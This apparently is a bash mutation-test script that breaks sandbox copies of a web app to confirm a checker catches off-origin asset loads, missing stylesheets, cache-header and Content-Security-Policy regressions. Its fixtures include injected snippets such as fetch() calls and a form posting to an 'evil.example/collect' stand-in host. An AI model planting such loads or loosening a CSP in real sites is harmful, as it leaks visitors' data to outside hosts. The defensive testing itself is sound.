#!/usr/bin/env bash
# Tests test-third-party-assets.sh itself: each case below breaks a copy of
# webapp/ in one way the website could regress, and the case passes only when
# the named check reports FAIL. An unbroken copy must pass every check, which
# also proves that links, canonical URLs, metadata and URLs shown as text are
# not mistaken for loads from another origin.
#
# Usage:  webapp/deploy/test-third-party-assets-mutations.sh [path/to/webapp]
# The copy needs every served file, including the ones fetch-vendored.sh
# downloads. With node_modules installed in webapp/deploy, the stylesheet
# rebuild cases run as well.
set -uo pipefail

DEPLOY_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WEBAPP="${1:-$(dirname "$DEPLOY_DIR")}"
WEBAPP="$(cd "$WEBAPP" && pwd)"
TEST="$DEPLOY_DIR/test-third-party-assets.sh"

PASS=0; FAIL=0
SANDBOX="$(mktemp -d)"
trap 'rm -rf "$SANDBOX"' EXIT

fresh_copy() {
    rm -rf "$SANDBOX/webapp"
    rsync -a --exclude node_modules "$WEBAPP/" "$SANDBOX/webapp/"
    if [ -d "$WEBAPP/deploy/node_modules" ]; then
        ln -s "$WEBAPP/deploy/node_modules" "$SANDBOX/webapp/deploy/node_modules"
    fi
}

# Appends the given markup just before </body> of the given page.
inject() { # page markup
    MARKUP="$2" perl -0pi -e 's{</body>}{$ENV{MARKUP}\n</body>}' "$SANDBOX/webapp/$1"
}

STYLESHEET_LINK() {
    printf '<link rel="stylesheet" href="/public/css/%s" />' \
        "$(basename "$(find "$SANDBOX/webapp/public/css" -name 'site.*.css' | head -1)")"
}

new_page() { # name extra-markup [with-stylesheet]
    {
        printf '<!DOCTYPE html>\n<html lang="en">\n<head>\n<meta charset="utf-8" />\n'
        [ "${3:-yes}" = yes ] && STYLESHEET_LINK
        printf '\n</head>\n<body>\n%s\n</body>\n</html>\n' "$2"
    } > "$SANDBOX/webapp/$1"
}

run_test() { bash "$TEST" "$@" "$SANDBOX/webapp" 2>&1; }

expect_fail() { # description check-name mutation [test options]
    local description="$1" check="$2" mutation="$3"; shift 3
    fresh_copy
    "$mutation"
    local out
    out="$(run_test "$@")"
    if printf '%s\n' "$out" | grep -qxF "  FAIL $check"; then
        printf '  ok   %s\n' "$description"; PASS=$((PASS + 1))
    else
        printf '  FAIL %s\n       expected "%s" to fail; output:\n' "$description" "$check"
        printf '%s\n' "$out" | sed 's/^/       | /'
        FAIL=$((FAIL + 1))
    fi
}

ORIGIN="no page or stylesheet loads from another origin"

m_srcset_single()  { inject index.html "<img alt=\"\" srcset='https://evil.example/a.png 2x' />"; }
m_svg_image()      { inject index.html '<svg><image href="https://evil.example/a.png" /></svg>'; }
m_svg_use()        { inject index.html '<svg><use xlink:href="//evil.example/s.svg#i" /></svg>'; }
m_style_single()   { inject index.html "<div style='background:url(https://evil.example/a.png)'></div>"; }
m_script_src_prop(){ inject index.html '<script>var s = document.createElement("script"); s.src = "https://evil.example/a.js";</script>'; }
m_fetch()          { inject docs.html "<script>fetch('https://evil.example/collect');</script>"; }
m_form_action()    { inject privacy.html '<form action="https://evil.example/collect" method="post"></form>'; }
m_css_import()     { printf '@import url("https://evil.example/a.css");\n' >> "$(find "$SANDBOX/webapp/public/css" -name 'site.*.css' | head -1)"; }
m_new_page_remote(){ new_page terms.html '<script src="https://evil.example/a.js"></script>'; }
m_new_page_nocss() { new_page terms.html '<p>Terms</p>' no; }
m_relative_css()   { perl -pi -e 's{href="/public/css/}{href="public/css/}' "$SANDBOX/webapp/index.html"; }
m_relative_js()    { perl -pi -e 's{src="/public/vendor/}{src="public/vendor/}' "$SANDBOX/webapp/index.html"; }
m_missing_vendor() { find "$SANDBOX/webapp/public/vendor" -name '*.js' -print -quit | xargs rm -f; }
m_nginx_no_expires(){ perl -0pi -e 's#(location / \{[^}]*?)\n\s*expires -1;#$1#s' "$SANDBOX/webapp/deploy/nginx.conf"; }
m_nginx_page_header(){ perl -0pi -e 's#(location = /docs \{)#$1\n        add_header Cache-Control "no-cache";#' "$SANDBOX/webapp/deploy/nginx.conf"; }
m_nginx_csp_remote(){ perl -pi -e "s{script-src 'self'}{script-src 'self' https://cdn.example}" "$SANDBOX/webapp/deploy/nginx.conf"; }
m_nginx_no_csp()   { perl -ni -e 'print unless /Content-Security-Policy/' "$SANDBOX/webapp/deploy/nginx.conf"; }
m_unreadable_page(){ new_page 'terms of use.html' '<p>Terms</p>'; }
m_new_page_class() { new_page terms.html '<p class="pt-[13px]">Terms</p>'; }

echo "mutating copies of $WEBAPP"

fresh_copy
BASELINE="$(run_test)"
if printf '%s\n' "$BASELINE" | grep -q '^  FAIL '; then
    printf '  FAIL the unmodified copy passes every check\n'
    printf '%s\n' "$BASELINE" | sed 's/^/       | /'
    FAIL=$((FAIL + 1))
else
    printf '  ok   the unmodified copy passes every check\n'; PASS=$((PASS + 1))
fi

expect_fail "single-quoted srcset on another origin"        "$ORIGIN" m_srcset_single
expect_fail "SVG <image href> on another origin"             "$ORIGIN" m_svg_image
expect_fail "SVG <use xlink:href> on another origin"         "$ORIGIN" m_svg_use
expect_fail "single-quoted inline style url()"               "$ORIGIN" m_style_single
expect_fail "script that sets src to another origin"         "$ORIGIN" m_script_src_prop
expect_fail "script that fetches from another origin"        "$ORIGIN" m_fetch
expect_fail "form that posts to another origin"              "$ORIGIN" m_form_action
expect_fail "stylesheet @import from another origin"         "$ORIGIN" m_css_import
expect_fail "new page loading a remote script"               "$ORIGIN" m_new_page_remote
expect_fail "new page without the compiled stylesheet" \
    "every page links the compiled stylesheet" m_new_page_nocss
expect_fail "stylesheet linked by a relative path" \
    "every page loads its stylesheet and scripts from the site root" m_relative_css
expect_fail "script loaded by a relative path" \
    "every page loads its stylesheet and scripts from the site root" m_relative_js
expect_fail "vendored script missing" \
    "every recorded third-party file has its recorded sha256" m_missing_vendor
expect_fail "page the URL scanner cannot read" \
    "scan-asset-urls.pl read every page and stylesheet" m_unreadable_page
expect_fail "deploy without the vendored script" \
    "deploy.sh succeeds on a copy of webapp/" m_missing_vendor
expect_fail "page served without revalidation" \
    "nginx makes browsers revalidate every page" m_nginx_no_expires
expect_fail "page location with its own add_header" \
    "nginx makes browsers revalidate every page" m_nginx_page_header
expect_fail "Content-Security-Policy allows another origin" \
    "nginx sends a Content-Security-Policy that allows only the site itself" m_nginx_csp_remote
expect_fail "Content-Security-Policy missing" \
    "nginx sends a Content-Security-Policy that allows only the site itself" m_nginx_no_csp
if [ -d "$WEBAPP/deploy/node_modules" ]; then
    expect_fail "new page using a class the stylesheet lacks" \
        "rebuilding from package-lock.json reproduces the committed files" m_new_page_class --rebuild
else
    echo "  skip new page using a class the stylesheet lacks (no node_modules)"
fi

echo
if [ "$FAIL" -eq 0 ]; then echo "all $PASS passed"; else echo "$FAIL failed, $PASS passed"; exit 1; fi
